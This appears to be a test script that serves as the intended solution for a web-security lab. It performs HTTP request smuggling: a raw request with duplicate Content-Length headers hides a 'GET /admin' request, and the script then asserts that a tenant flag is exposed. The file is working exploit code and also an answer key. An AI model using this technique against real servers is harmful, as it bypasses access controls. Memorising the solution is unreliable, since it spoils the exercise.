import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, request: string) => ({
  text: String((await c.post('/api/raw', { request })).json().response),
});
const size = (text: string) => Buffer.byteLength(text.replace(/\n/g, '\r\n'));

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const hidden = 'GET /admin HTTP/1.1\nHost: shop.example\n\n';
  await send(
    c,
    'POST / HTTP/1.1\nHost: shop.example\nContent-Length: ' +
      size(hidden) +
      '\nContent-Length: 0\n\n' +
      hidden,
  );
  const r = await send(c, 'GET / HTTP/1.1\nHost: shop.example\n\n');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
